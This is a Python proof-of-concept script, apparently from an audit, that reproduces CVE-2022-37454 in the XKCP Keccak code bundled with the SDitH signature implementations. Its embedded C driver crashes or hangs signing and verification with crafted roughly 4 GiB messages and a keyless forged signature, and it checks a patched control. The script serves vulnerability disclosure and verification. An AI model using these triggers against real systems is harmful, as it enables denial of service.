#!/usr/bin/env python3
"""Reproduce SDitH-18: bundled XKCP Keccak sponge carries CVE-2022-37454 and
crashes or hangs direct signing/verification APIs on ~4 GiB messages.

All-24 source pins and 12-set reachability are source-derived. Executed signal
witnesses are limited to direct sdith_sign/sdith_verify on the listed
representative host builds; NIST wrappers require valid ~4 GiB caller
buffers/copies and were not executed. The times4 primitive defect is pinned,
but only the fixed/parameter-derived in-tree proof-of-work call is assessed;
exported low-level vector XOF APIs are outside this finding.

Checks across all 24 Reference_Implementation (12) and Optimized_Implementation
(12) directories:
  1. Source pinning: byte-identical SHA-256 digests of lib/sha3/KeccakSponge.inc
     (c28166b9ce0f2c70d1ee01f6308568b10a124d113f24ef3d6859b475f54beb3e),
     lib/sha3/KeccakSpongetimes4.inc, src/sdith_signature.c, src/sdith_prng.c,
     src/sdith_signature_parameters.c, and generator/sign.c across all 24
     directories (plus lib/sha3/avx2/KeccakP-1600-AVX2.s across all 12 Optimized
     directories), confirming the unpatched 32-bit unsigned addition
     `if (partialBlock+instance->byteIOIndex > rateInBytes)` (CVE-2022-37454),
     plus the fixed/parameter-derived in-tree batched proof-of-work XOF call
     anchors (the exported low-level vector APIs are not assessed).
  2. Exact 12-set Hash_piop prefix and byteIOIndex audit (both parsed from
     src/sdith_signature_parameters.c and verified live in C via
     compute_extended_parameters and Keccak_HashInstance.sponge.byteIOIndex):
       - Category I (cat1_*, SHAKE128 rate R = 168 B):
         prefix = 1 + 16 + 54 + 32 + 64 = 167 B -> byteIOIndex B = 167
         (crash [2^32 - 167, 2^32 - 1]; infinite loop at 2^32).
       - Category III (cat3_*, SHAKE256 rate R = 136 B):
         prefix = 1 + 24 + 74 + 48 + 96 = 243 B -> byteIOIndex B = 107
         (crash [2^32 - 107, 2^32 - 1]; infinite loop [2^32, 2^32 + 28]).
       - Category V (cat5_*, SHAKE256 rate R = 136 B):
         prefix = 1 + 32 + 100 + 64 + 128 = 325 B -> byteIOIndex B = 53
         (crash [2^32 - 53, 2^32 - 1]; infinite loop [2^32, 2^32 + 82]).
  3. Clean-checkout C runtime witnesses in a TemporaryDirectory via CMake + GCC
     across Reference_Implementation/{cat1_fast,cat3_fast,cat5_fast} (and
     Optimized_Implementation/cat1_fast when host x86-64 supports AVX2, AES-NI,
     and PCLMULQDQ):
       - Both sdith_verify (with an honest signature on "abc" and with a keyless
         zero-seed GGM+PoW crafted signature built without sk or pk) and
         sdith_sign crash with SIGSEGV at message_bytes = 2^32 - B and 2^32 - 1.
       - sdith_verify (and sdith_sign on cat1_fast) enter a deterministic
         infinite loop caught by alarm(1) (SIGALRM) at message_bytes = 2^32
         (and at 2^32 + 10 and 2^32 + R - B - 1 on cat3_fast and cat5_fast).
       - Controls: normal honest sign/verify returns 1; unmodified cat1_fast
         sdith_verify at message_bytes = 2^32 - 168 (2^32 - B - 1) returns 0
         cleanly; patching lib/sha3/KeccakSponge.inc (and KeccakSpongetimes4.inc)
         with `if (dataByteLen - i > rateInBytes - instance->byteIOIndex)` in a
         temporary copy makes 2^32 - 167 and 2^32 return 0 cleanly.

Exit status: 0 PASS, 1 FAIL, 77 SKIP (non-LP64/32-bit-unsigned-int platform,
missing cmake/gcc/make, or unavailable ~4.1 GiB MAP_NORESERVE anonymous mmap).
"""

from __future__ import annotations

import argparse
import concurrent.futures
import hashlib
import json
import math
import os
import re
import shutil
import signal
import struct
import subprocess
import sys
import tempfile
import time
from pathlib import Path


HERE = Path(__file__).resolve().parent
PKG = HERE / "submission/submission_package"
REF_ROOT = PKG / "Reference_Implementation"
OPT_ROOT = PKG / "Optimized_Implementation"

CANDIDATE = "SDitH-18"
TWO32 = 1 << 32
LOG2_INV_TARGET_DENSITY = 6.64385618977  # exact constant in compute_rsd_codim

SETS = (
    "cat1_fast", "cat1_fast_cipherpow", "cat1_short", "cat1_short_cipherpow",
    "cat3_fast", "cat3_fast_cipherpow", "cat3_short", "cat3_short_cipherpow",
    "cat5_fast", "cat5_fast_cipherpow", "cat5_short", "cat5_short_cipherpow",
)

PINNED_24 = {
    "lib/sha3/KeccakSponge.inc":
        "c28166b9ce0f2c70d1ee01f6308568b10a124d113f24ef3d6859b475f54beb3e",
    "lib/sha3/KeccakSpongetimes4.inc":
        "f39d6eefd8b83e6b9cca7a2f36a4a3d98008fc970e15c88be018ae5bdce7ff25",
    "src/sdith_signature.c":
        "99685ad55272b44d5cc6f7ae20b4822d168a1bf75a8f9fcbb2e0e1f2d8dd7aec",
    "src/sdith_prng.c":
        "aa8b9d804759c70cf2f26391daa02b6a97e8c235b81af208cd6c86e473758322",
    "src/sdith_signature_parameters.c":
        "8a851aee6e180a1b775b7b6856b050db974e701551be94f1ee7f7923ebb26f70",
    "generator/sign.c":
        "63a64f85f628c254551936fa246d2a81e79932c0e4397a4e6390995430b2c76b",
}

PINNED_OPT12 = {
    "lib/sha3/avx2/KeccakP-1600-AVX2.s":
        "050e0fbfac10a5db257dfbeafbad64391155c613638a6665715f5a24d6b5bf26",
}

EXPECTED_CATEGORY_METRICS = {
    128: {
        "lambda_bytes": 16,
        "rsd_codim": 432,
        "rsd_codim_bytes": 54,
        "degree": 4,
        "cz_bytes": 64,
        "prefix_bytes": 167,
        "rate_bytes": 168,
        "byte_io_index": 167,
        "crash_count": 167,
        "hang_max_offset": 0,
    },
    192: {
        "lambda_bytes": 24,
        "rsd_codim": 592,
        "rsd_codim_bytes": 74,
        "degree": 4,
        "cz_bytes": 96,
        "prefix_bytes": 243,
        "rate_bytes": 136,
        "byte_io_index": 107,
        "crash_count": 107,
        "hang_max_offset": 28,
    },
    256: {
        "lambda_bytes": 32,
        "rsd_codim": 800,
        "rsd_codim_bytes": 100,
        "degree": 4,
        "cz_bytes": 128,
        "prefix_bytes": 325,
        "rate_bytes": 136,
        "byte_io_index": 53,
        "crash_count": 53,
        "hang_max_offset": 82,
    },
}

PROBE_C = r"""
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <sys/mman.h>
#include <unistd.h>

int main(void) {
  if (sizeof(size_t) != 8) {
    printf("SKIP_REASON=sizeof(size_t)!=8\n");
    return 77;
  }
  if (sizeof(unsigned int) != 4) {
    printf("SKIP_REASON=sizeof(unsigned_int)!=4\n");
    return 77;
  }
  size_t len = (1ULL << 32) + (128ULL << 20);
  unsigned char* p = mmap(NULL, len, PROT_READ,
                          MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
  if (p == MAP_FAILED) {
    printf("SKIP_REASON=mmap_4.1GiB_failed\n");
    return 77;
  }
  volatile unsigned char check = p[0] ^ p[(1ULL << 32) + 100];
  munmap(p, len);
  int avx2_ok = 0;
#if defined(__x86_64__)
  if (__builtin_cpu_supports("avx2") && __builtin_cpu_supports("aes") &&
      __builtin_cpu_supports("pclmul") && __builtin_cpu_supports("sse2")) {
    avx2_ok = 1;
  }
#endif
  printf("PROBE_OK=1 AVX2=%d ZERO=%u\n", avx2_ok, (unsigned)check);
  return 0;
}
"""

WITNESS_DRIVER_C = r"""
#define _GNU_SOURCE
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/resource.h>
#ifdef __linux__
#include <sys/prctl.h>
#endif
#include <unistd.h>

#include "KeccakHash.h"
#include "sdith_signature.h"
#include "vole_private.h"

extern const uint8_t HASH_PIOP_PREFIX;
void compute_extended_parameters(extended_parameters_t* res,
                                 const signature_parameters* sig_params);

typedef struct {
  const char* name;
  const signature_parameters* params;
} named_param_t;

static const named_param_t ALL_PARAMS[12] = {
    {"cat1_fast", &CAT1_FAST_PARAMETERS},
    {"cat1_fast_cipherpow", &CAT1_FAST_CIPHERPOW_PARAMETERS},
    {"cat1_short", &CAT1_SHORT_PARAMETERS},
    {"cat1_short_cipherpow", &CAT1_SHORT_CIPHERPOW_PARAMETERS},
    {"cat3_fast", &CAT3_FAST_PARAMETERS},
    {"cat3_fast_cipherpow", &CAT3_FAST_CIPHERPOW_PARAMETERS},
    {"cat3_short", &CAT3_SHORT_PARAMETERS},
    {"cat3_short_cipherpow", &CAT3_SHORT_CIPHERPOW_PARAMETERS},
    {"cat5_fast", &CAT5_FAST_PARAMETERS},
    {"cat5_fast_cipherpow", &CAT5_FAST_CIPHERPOW_PARAMETERS},
    {"cat5_short", &CAT5_SHORT_PARAMETERS},
    {"cat5_short_cipherpow", &CAT5_SHORT_CIPHERPOW_PARAMETERS},
};

static const signature_parameters* find_params(const char* name) {
  for (size_t i = 0; i < 12; ++i) {
    if (strcmp(ALL_PARAMS[i].name, name) == 0) return ALL_PARAMS[i].params;
  }
  return NULL;
}

static void* zalloc64(size_t n) {
  void* p = NULL;
  size_t cap = ((n + 63ULL) & ~63ULL) + 64ULL;
  if (posix_memalign(&p, 64, cap) != 0) abort();
  memset(p, 0, cap);
  return p;
}

static void write_file_exact(const char* path, const void* buf, size_t n) {
  FILE* f = fopen(path, "wb");
  if (!f) abort();
  if (n > 0 && fwrite(buf, 1, n, f) != n) abort();
  fclose(f);
}

static void read_file_exact(const char* path, void* buf, size_t n) {
  FILE* f = fopen(path, "rb");
  if (!f) abort();
  if (n > 0 && fread(buf, 1, n, f) != n) abort();
  fclose(f);
}

/* Construct a keyless self-consistent zero-seed GGM signature with no sk or pk:
 * all signature fields are zero (including hash_piop = 0 and ggm_sibling_path = 0)
 * except the 4-byte proofow_ctr_reveal ground purely against hash_piop = 0 so
 * delta0 != 0 and estimate_topen <= target_topen. */
static uint64_t build_keyless_signature(const signature_parameters* sig_params,
                                        uint8_t* sig_out,
                                        uint8_t* tmp_space) {
  extended_parameters_t par;
  compute_extended_parameters(&par, sig_params);
  uint64_t sig_b = sdith_signature_bytes(sig_params);
  memset(sig_out, 0, sig_b);

  proofow_ctx_t* pow_ctx =
      (proofow_ctx_t*)zalloc64(par.vole_params.bytes_of_proofow_ctx());
  uint8_t* delta0 = (uint8_t*)zalloc64(par.delta0_capacity);
  uint32_t* hidden_idx = (uint32_t*)zalloc64(par.tau * sizeof(uint32_t));
  uint8_t zero_hash_piop[64] = {0};

  uint64_t pow_ctr = 0;
  par.vole_params.proofow_init(pow_ctx, par.lambda, par.kappa, par.tau,
                               par.proofow_w, zero_hash_piop);
  while (1) {
    memset(delta0, 0, par.delta0_capacity);
    int r = par.vole_params.proofow_grind_w(pow_ctx, delta0, &pow_ctr);
    if (!r) abort();
    if (bitvec_is_zero_nonct(delta0, par.tau * par.kappa)) {
      ++pow_ctr;
      continue;
    }
    hidden_leaves_indexes2(par.kappa, par.tau, hidden_idx, delta0);
    uint64_t topen = estimate_topen(par.tau, par.kappa, par.target_topen,
                                    hidden_idx, tmp_space);
    if (topen <= par.target_topen) break;
    ++pow_ctr;
  }
  /* proofow_ctr_reveal is the final 4 bytes of the serialized signature. */
  memcpy(sig_out + (sig_b - 4), &pow_ctr, 4);

  free(hidden_idx);
  free(delta0);
  free(pow_ctx);
  return pow_ctr;
}

static int cmd_check12(void) {
  uint8_t zeros[256] = {0};
  for (size_t i = 0; i < 12; ++i) {
    extended_parameters_t par;
    compute_extended_parameters(&par, ALL_PARAMS[i].params);
    xof_ctx ctx;
    memset(&ctx, 0, sizeof(ctx));
    par.vole_params.xof.xof_init_and_seed(&ctx, &HASH_PIOP_PREFIX, 1);
    par.vole_params.xof.xof_seed(&ctx, zeros, par.lambda_bytes);
    par.vole_params.xof.xof_seed(&ctx, zeros, par.rsd_codim_bytes);
    par.vole_params.xof.xof_seed(&ctx, zeros, 2 * par.lambda_bytes);
    par.vole_params.xof.xof_seed(&ctx, zeros, par.degree * par.lambda_bytes);
    const Keccak_HashInstance* inst = (const Keccak_HashInstance*)&ctx;
    uint64_t prefix = 1 + par.lambda_bytes + par.rsd_codim_bytes +
                      2 * par.lambda_bytes + par.degree * par.lambda_bytes;
    printf("SET=%s LAMBDA=%llu CODIM=%llu CODIM_B=%llu DEG=%llu PREFIX=%llu "
           "RATE_B=%u BYTE_IO=%u\n",
           ALL_PARAMS[i].name,
           (unsigned long long)par.lambda,
           (unsigned long long)par.rsd_codim,
           (unsigned long long)par.rsd_codim_bytes,
           (unsigned long long)par.degree,
           (unsigned long long)prefix,
           inst->sponge.rate / 8U,
           inst->sponge.byteIOIndex);
  }
  return 0;
}

static int cmd_prepare(const char* param_name, const char* fixture_dir) {
  const signature_parameters* p = find_params(param_name);
  if (!p) return 2;

  uint64_t pk_b = sdith_public_key_bytes(p);
  uint64_t sk_b = sdith_secret_key_bytes(p);
  uint64_t sig_b = sdith_signature_bytes(p);
  uint64_t kg_ent_b = sdith_keygen_entropy_bytes(p);
  uint64_t sg_ent_b = sdith_signature_entropy_bytes(p);
  uint64_t tmp_b = sdith_keygen_tmp_bytes(p);
  if (sdith_signature_tmp_bytes(p) > tmp_b) tmp_b = sdith_signature_tmp_bytes(p);
  if (sdith_verify_tmp_bytes(p) > tmp_b) tmp_b = sdith_verify_tmp_bytes(p);

  uint8_t* pk = zalloc64(pk_b);
  uint8_t* sk = zalloc64(sk_b);
  uint8_t* sig_valid = zalloc64(sig_b);
  uint8_t* sig_keyless = zalloc64(sig_b);
  uint8_t* kg_ent = zalloc64(kg_ent_b);
  uint8_t* sg_ent = zalloc64(sg_ent_b);
  uint8_t* tmp = zalloc64(tmp_b);

  for (uint64_t i = 0; i < kg_ent_b; ++i) kg_ent[i] = (uint8_t)(0x31U + 17U * i);
  for (uint64_t i = 0; i < sg_ent_b; ++i) sg_ent[i] = (uint8_t)(0xA5U + 29U * i);

  sdith_keygen(p, sk, pk, kg_ent, tmp);
  sdith_sign(p, sig_valid, "abc", 3, sk, sg_ent, tmp);
  uint8_t ok_abc = sdith_verify(p, sig_valid, "abc", 3, pk, tmp);
  uint8_t ok_abd = sdith_verify(p, sig_valid, "abd", 3, pk, tmp);

  uint64_t keyless_ctr = build_keyless_signature(p, sig_keyless, tmp);
  uint8_t ok_keyless_short = sdith_verify(p, sig_keyless, "abc", 3, pk, tmp);

  char path[512];
  snprintf(path, sizeof(path), "%s/%s.pk", fixture_dir, param_name);
  write_file_exact(path, pk, pk_b);
  snprintf(path, sizeof(path), "%s/%s.sk", fixture_dir, param_name);
  write_file_exact(path, sk, sk_b);
  snprintf(path, sizeof(path), "%s/%s.sig_valid", fixture_dir, param_name);
  write_file_exact(path, sig_valid, sig_b);
  snprintf(path, sizeof(path), "%s/%s.sig_keyless", fixture_dir, param_name);
  write_file_exact(path, sig_keyless, sig_b);

  printf("HONEST_OK=%u WRONG_MSG=%u KEYLESS_SHORT=%u KEYLESS_CTR=%llu\n",
         (unsigned)ok_abc, (unsigned)ok_abd, (unsigned)ok_keyless_short,
         (unsigned long long)keyless_ctr);
  return (ok_abc == 1 && ok_abd == 0 && ok_keyless_short == 0) ? 0 : 1;
}

static int cmd_run(const char* param_name, const char* fixture_dir,
                   const char* op, uint64_t mlen, unsigned int alarm_s) {
  const signature_parameters* p = find_params(param_name);
  if (!p) return 2;

  /* Suppress core dumps (including Linux piped systemd-coredump helpers) so
   * expected SIGSEGV child witnesses exit in milliseconds without core I/O. */
  struct rlimit rl = {0, 0};
  (void)setrlimit(RLIMIT_CORE, &rl);
#ifdef __linux__
  (void)prctl(PR_SET_DUMPABLE, 0, 0, 0, 0);
#endif

  uint64_t pk_b = sdith_public_key_bytes(p);
  uint64_t sk_b = sdith_secret_key_bytes(p);
  uint64_t sig_b = sdith_signature_bytes(p);
  uint64_t sg_ent_b = sdith_signature_entropy_bytes(p);
  uint64_t tmp_b = sdith_signature_tmp_bytes(p);
  if (sdith_verify_tmp_bytes(p) > tmp_b) tmp_b = sdith_verify_tmp_bytes(p);

  uint8_t* pk = zalloc64(pk_b);
  uint8_t* sk = zalloc64(sk_b);
  uint8_t* sig = zalloc64(sig_b);
  uint8_t* sg_ent = zalloc64(sg_ent_b);
  uint8_t* tmp = zalloc64(tmp_b);
  for (uint64_t i = 0; i < sg_ent_b; ++i) sg_ent[i] = (uint8_t)(0x5CU + 13U * i);

  char path[512];
  snprintf(path, sizeof(path), "%s/%s.pk", fixture_dir, param_name);
  read_file_exact(path, pk, pk_b);
  snprintf(path, sizeof(path), "%s/%s.sk", fixture_dir, param_name);
  read_file_exact(path, sk, sk_b);
  if (strcmp(op, "verify_valid") == 0) {
    snprintf(path, sizeof(path), "%s/%s.sig_valid", fixture_dir, param_name);
    read_file_exact(path, sig, sig_b);
  } else if (strcmp(op, "verify_keyless") == 0) {
    snprintf(path, sizeof(path), "%s/%s.sig_keyless", fixture_dir, param_name);
    read_file_exact(path, sig, sig_b);
  } else if (strcmp(op, "sign") != 0) {
    return 2;
  }

  const size_t align2m = 2ULL << 20;
  size_t map_need = (size_t)mlen + (64ULL << 20);
  if (map_need < (1ULL << 32) + (64ULL << 20)) {
    map_need = (1ULL << 32) + (64ULL << 20);
  }
  size_t map_raw_len = map_need + align2m;
  uint8_t* raw = mmap(NULL, map_raw_len, PROT_READ,
                      MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
  if (raw == MAP_FAILED) return 77;
  uintptr_t aligned_addr = ((uintptr_t)raw + (align2m - 1)) & ~(uintptr_t)(align2m - 1);
  const uint8_t* msg = (const uint8_t*)aligned_addr;
#ifdef MADV_HUGEPAGE
  (void)madvise((void*)aligned_addr, map_need, MADV_HUGEPAGE);
#endif

  if (alarm_s > 0) alarm(alarm_s);

  if (strcmp(op, "sign") == 0) {
    sdith_sign(p, sig, msg, mlen, sk, sg_ent, tmp);
    printf("RESULT=signed\n");
  } else {
    uint8_t ok = sdith_verify(p, sig, msg, mlen, pk, tmp);
    printf("RESULT=%u\n", (unsigned)ok);
  }
  fflush(stdout);
  munmap(raw, map_raw_len);
  return 0;
}

int main(int argc, char** argv) {
  if (argc == 2 && strcmp(argv[1], "check12") == 0) {
    return cmd_check12();
  }
  if (argc == 4 && strcmp(argv[1], "prepare") == 0) {
    return cmd_prepare(argv[2], argv[3]);
  }
  if (argc == 7 && strcmp(argv[1], "run") == 0) {
    uint64_t mlen = strtoull(argv[5], NULL, 0);
    unsigned int alarm_s = (unsigned int)strtoul(argv[6], NULL, 0);
    return cmd_run(argv[2], argv[3], argv[4], mlen, alarm_s);
  }
  fprintf(stderr, "invalid arguments\n");
  return 2;
}
"""

UNPATCHED_SNIPPET = """\
            partialBlock = (unsigned int)(dataByteLen - i);
            if (partialBlock+instance->byteIOIndex > rateInBytes)
                partialBlock = rateInBytes-instance->byteIOIndex;"""

PATCHED_SNIPPET = """\
            if (dataByteLen - i > rateInBytes - instance->byteIOIndex)
                partialBlock = rateInBytes - instance->byteIOIndex;
            else
                partialBlock = (unsigned int)(dataByteLen - i);"""


def sha256_file(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def check_pinned_sources() -> dict:
    checked = 0
    for tree_name, root in (("Reference_Implementation", REF_ROOT),
                            ("Optimized_Implementation", OPT_ROOT)):
        for pset in SETS:
            base = root / pset
            for rel, expected in PINNED_24.items():
                fp = base / rel
                if not fp.is_file():
                    raise AssertionError(f"missing {tree_name}/{pset}/{rel}")
                actual = sha256_file(fp)
                if actual != expected:
                    raise AssertionError(
                        f"SHA-256 mismatch on {tree_name}/{pset}/{rel}: "
                        f"got {actual}, expected {expected}"
                    )
                checked += 1

    opt_checked = 0
    for pset in SETS:
        base = OPT_ROOT / pset
        for rel, expected in PINNED_OPT12.items():
            fp = base / rel
            if not fp.is_file():
                raise AssertionError(f"missing Optimized_Implementation/{pset}/{rel}")
            actual = sha256_file(fp)
            if actual != expected:
                raise AssertionError(
                    f"SHA-256 mismatch on Optimized_Implementation/{pset}/{rel}: "
                    f"got {actual}, expected {expected}"
                )
            opt_checked += 1

    ref_base = REF_ROOT / "cat1_fast"
    sponge_text = (ref_base / "lib/sha3/KeccakSponge.inc").read_text()
    times4_text = (ref_base / "lib/sha3/KeccakSpongetimes4.inc").read_text()
    if sponge_text.count(UNPATCHED_SNIPPET) != 2:
        raise AssertionError(
            "expected 2 unpatched CVE-2022-37454 sites (SpongeAbsorb + SpongeSqueeze) "
            "in lib/sha3/KeccakSponge.inc"
        )
    if times4_text.count(UNPATCHED_SNIPPET) != 2:
        raise AssertionError(
            "expected 2 unpatched CVE-2022-37454 sites (SpongeAbsorb + SpongeSqueeze) "
            "in lib/sha3/KeccakSpongetimes4.inc"
        )

    sig_lines = (ref_base / "src/sdith_signature.c").read_text().splitlines()
    sign_block = "\n".join(sig_lines[469:477])
    verif_block = "\n".join(sig_lines[783:792])
    for label, block in (("sdith_sign:470-477", sign_block),
                         ("sdith_verify:784-792", verif_block)):
        for needle in (
            "&HASH_PIOP_PREFIX, 1",
            "pkey_seed, par.lambda_bytes",
            "pkey_y, par.rsd_codim_bytes",
            "hash_lines, 2 * par.lambda_bytes",
            "cz_pub_full, par.degree * par.lambda_bytes",
            "message, message_bytes",
        ):
            if needle not in block:
                raise AssertionError(f"{label} missing expected absorption {needle!r}")

    prng_lines = (ref_base / "src/sdith_prng.c").read_text().splitlines()
    prng_block = "\n".join(prng_lines[164:173])
    if prng_block.count("Keccak_HashUpdate(inst, in, in_bytes << 3);") != 2:
        raise AssertionError("expected xof_seed_shake{128,256} at src/sdith_prng.c:165-172")

    prng_text = "\n".join(prng_lines)
    for needle in (
        "xof_vector_init_and_seed_##SHAKE(xv, 4, s->h_piop, H_PIOP_BYTES);",
        "xof_vector_seed_##SHAKE(xv, 4, ctr_ptrs, 4);",
        "xof_vector_finalize_and_output_##SHAKE(xv, 4, out_ptrs, s->delta0_and_vgrind_bytes);",
    ):
        if prng_text.count(needle) != 1:
            raise AssertionError(f"expected one fixed/parameter-derived batched XOF call: {needle}")

    wrapper_text = (ref_base / "generator/sign.c").read_text()
    if "memcpy(sm, m, mlen);" not in wrapper_text or "memcpy(m, sm, *mlen);" not in wrapper_text:
        raise AssertionError("expected upfront message memcpy in generator/sign.c")

    # Verify complete src/ and lib/ tree byte-identity across all 12 Reference
    # directories and across all 12 Optimized directories.
    for tree_label, root in (("Reference_Implementation", REF_ROOT),
                             ("Optimized_Implementation", OPT_ROOT)):
        base_dir = root / "cat1_fast"
        rel_files = sorted(
            p.relative_to(base_dir)
            for sub in ("src", "lib")
            for p in (base_dir / sub).rglob("*")
            if p.is_file()
        )
        base_hashes = {rel: sha256_file(base_dir / rel) for rel in rel_files}
        for pset in SETS[1:]:
            other_dir = root / pset
            for rel, digest in base_hashes.items():
                if sha256_file(other_dir / rel) != digest:
                    raise AssertionError(
                        f"{tree_label}/{pset}/{rel} differs from cat1_fast/{rel}"
                    )

    return {
        "pinned_24dir_files": len(PINNED_24),
        "pinned_24dir_checks": checked,
        "pinned_opt12_checks": opt_checked,
    }


def parse_and_verify_12_sets() -> dict[str, dict]:
    text = (REF_ROOT / "cat1_fast/src/sdith_signature_parameters.c").read_text()
    block_re = re.compile(
        r"const\s+signature_parameters\s+(CAT[135]_[A-Z0-9_]+_PARAMETERS)\s*=\s*\{(.*?)\};",
        re.S,
    )
    parsed: dict[str, dict] = {}
    for sym, body in block_re.findall(text):
        set_name = sym.removesuffix("_PARAMETERS").lower()

        def grab_int(field: str) -> int:
            m = re.search(rf"\.{field}\s*=\s*([0-9]+)", body)
            if not m:
                raise AssertionError(f"{sym}: missing .{field}")
            return int(m.group(1))

        lam = grab_int("lambda")
        rsd_w = grab_int("rsd_w")
        rsd_n = grab_int("rsd_n")
        mux_depth = grab_int("mux_depth")

        if rsd_n % rsd_w != 0:
            raise AssertionError(f"{set_name}: rsd_n not divisible by rsd_w")
        rsd_nsw = rsd_n // rsd_w
        rsd_min_codim = math.ceil(rsd_w * math.log2(rsd_nsw) + LOG2_INV_TARGET_DENSITY)
        rsd_codim = (rsd_min_codim + 7) & ~7
        rsd_codim_bytes = (rsd_codim + 7) >> 3
        degree = mux_depth if mux_depth > 2 else 2
        lambda_bytes = lam >> 3
        cz_bytes = degree * lambda_bytes
        prefix_bytes = 1 + lambda_bytes + rsd_codim_bytes + 2 * lambda_bytes + cz_bytes
        rate_bytes = 168 if lam == 128 else 136
        byte_io_index = prefix_bytes % rate_bytes
        hang_max_offset = rate_bytes - byte_io_index - 1

        exp = EXPECTED_CATEGORY_METRICS[lam]
        row = {
            "lambda": lam,
            "lambda_bytes": lambda_bytes,
            "rsd_n": rsd_n,
            "rsd_w": rsd_w,
            "rsd_codim": rsd_codim,
            "rsd_codim_bytes": rsd_codim_bytes,
            "degree": degree,
            "cz_bytes": cz_bytes,
            "prefix_bytes": prefix_bytes,
            "rate_bytes": rate_bytes,
            "byte_io_index": byte_io_index,
            "crash_range": [TWO32 - byte_io_index, TWO32 - 1],
            "crash_count": byte_io_index,
            "hang_range": [TWO32, TWO32 + hang_max_offset],
            "hang_max_offset": hang_max_offset,
        }
        for key, expected_val in exp.items():
            if row[key] != expected_val:
                raise AssertionError(
                    f"{set_name}: {key}={row[key]}, expected {expected_val}"
                )
        parsed[set_name] = row

    if tuple( sorted(parsed) ) != tuple(sorted(SETS)):
        raise AssertionError(f"parsed parameter sets mismatch: {sorted(parsed)}")
    return parsed


def run_host_guard(td: Path) -> tuple[bool, str, bool]:
    if struct.calcsize("P") != 8:
        return False, f"non-64-bit Python pointer width ({struct.calcsize('P') * 8}-bit)", False
    if shutil.which("cmake") is None:
        return False, "cmake not found in PATH", False
    if shutil.which("gcc") is None:
        return False, "gcc not found in PATH", False
    if shutil.which("make") is None:
        return False, "make not found in PATH", False

    probe_src = td / "host_probe.c"
    probe_bin = td / "host_probe"
    probe_src.write_text(PROBE_C)
    comp = subprocess.run(
        ["gcc", "-O2", str(probe_src), "-o", str(probe_bin)],
        capture_output=True, text=True,
    )
    if comp.returncode != 0:
        return False, f"gcc failed to compile host probe: {comp.stderr.strip()}", False

    res = subprocess.run([str(probe_bin)], capture_output=True, text=True)
    if res.returncode == 77:
        return False, res.stdout.strip() or "host mmap/size_t probe skipped", False
    if res.returncode != 0:
        return False, f"host probe failed (rc={res.returncode})", False

    m = re.search(r"AVX2=([01])", res.stdout)
    has_avx2 = bool(m and m.group(1) == "1")
    return True, "ok", has_avx2


def patch_keccak_sponge(tree_dir: Path) -> None:
    for rel in ("lib/sha3/KeccakSponge.inc", "lib/sha3/KeccakSpongetimes4.inc"):
        fp = tree_dir / rel
        orig = fp.read_text()
        if orig.count(UNPATCHED_SNIPPET) != 2:
            raise AssertionError(f"{rel}: expected 2 unpatched sponge snippets")
        fp.write_text(orig.replace(UNPATCHED_SNIPPET, PATCHED_SNIPPET))


def build_target_tree(src_tree: Path, dst_tree: Path, driver_src: Path,
                      apply_patch: bool = False) -> Path:
    shutil.copytree(src_tree, dst_tree)
    if apply_patch:
        patch_keccak_sponge(dst_tree)
    build_dir = dst_tree / "build"
    env = os.environ.copy()
    env["CC"] = "gcc"
    cfg = subprocess.run(
        [
            "cmake",
            "-G", "Unix Makefiles",
            "-S", str(dst_tree),
            "-B", str(build_dir),
            "-DCMAKE_C_COMPILER=gcc",
            "-DCMAKE_BUILD_TYPE=Release",
            "-DBUILD_KATS=OFF",
        ],
        env=env,
        capture_output=True,
        text=True,
    )
    if cfg.returncode != 0:
        raise RuntimeError(f"cmake configure failed for {dst_tree.name}:\n{cfg.stderr}")

    bld = subprocess.run(
        ["cmake", "--build", str(build_dir), "--target", "sdith", "-j8"],
        env=env,
        capture_output=True,
        text=True,
    )
    if bld.returncode != 0:
        raise RuntimeError(f"cmake build failed for {dst_tree.name}:\n{bld.stderr}")

    snp_inc = (
        dst_tree / "lib/sha3/avx2"
        if (dst_tree / "lib/sha3/avx2").is_dir()
        else dst_tree / "lib/sha3/opt64"
    )
    exe = dst_tree / f"witness_{dst_tree.name}"
    link = subprocess.run(
        [
            "gcc", "-O3", "-DNDEBUG",
            f"-I{dst_tree / 'src'}",
            f"-I{dst_tree / 'lib/sha3'}",
            f"-I{snp_inc}",
            str(driver_src),
            str(build_dir / "libsdith.a"),
            str(build_dir / "lib/sha3/libsha3.a"),
            str(build_dir / "lib/aes/libaes.a"),
            "-lm",
            "-o", str(exe),
        ],
        capture_output=True,
        text=True,
    )
    if link.returncode != 0:
        raise RuntimeError(f"driver link failed for {dst_tree.name}:\n{link.stderr}")
    return exe


def verify_live_12_sets(exe: Path, parsed: dict[str, dict]) -> None:
    res = subprocess.run([str(exe), "check12"], capture_output=True, text=True, check=True)
    seen = set()
    for line in res.stdout.strip().splitlines():
        kv = dict(item.split("=", 1) for item in line.split())
        name = kv["SET"]
        seen.add(name)
        exp = parsed[name]
        checks = {
            "lambda": int(kv["LAMBDA"]),
            "rsd_codim": int(kv["CODIM"]),
            "rsd_codim_bytes": int(kv["CODIM_B"]),
            "degree": int(kv["DEG"]),
            "prefix_bytes": int(kv["PREFIX"]),
            "rate_bytes": int(kv["RATE_B"]),
            "byte_io_index": int(kv["BYTE_IO"]),
        }
        for field, val in checks.items():
            if val != exp[field]:
                raise AssertionError(
                    f"C live check12 mismatch on {name}.{field}: C={val} != {exp[field]}"
                )
    if seen != set(SETS):
        raise AssertionError(f"check12 covered {sorted(seen)}, expected all 12 sets")


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--json", action="store_true", help="emit JSON report")
    args = parser.parse_args()

    t_start = time.monotonic()

    # 1. Source pinning across all 24 directories
    pin_info = check_pinned_sources()
    if not args.json:
        print(
            f"[1/4] Pinned SHA-256 across all 24 directories "
            f"({pin_info['pinned_24dir_checks']} shared-file checks + "
            f"{pin_info['pinned_opt12_checks']} Optimized AVX2 checks): OK"
        )

    # 2. Exact 12-set Hash_piop prefix & byteIOIndex verification
    parsed_sets = parse_and_verify_12_sets()
    if not args.json:
        for rep in ("cat1_fast", "cat3_fast", "cat5_fast"):
            m = parsed_sets[rep]
            print(
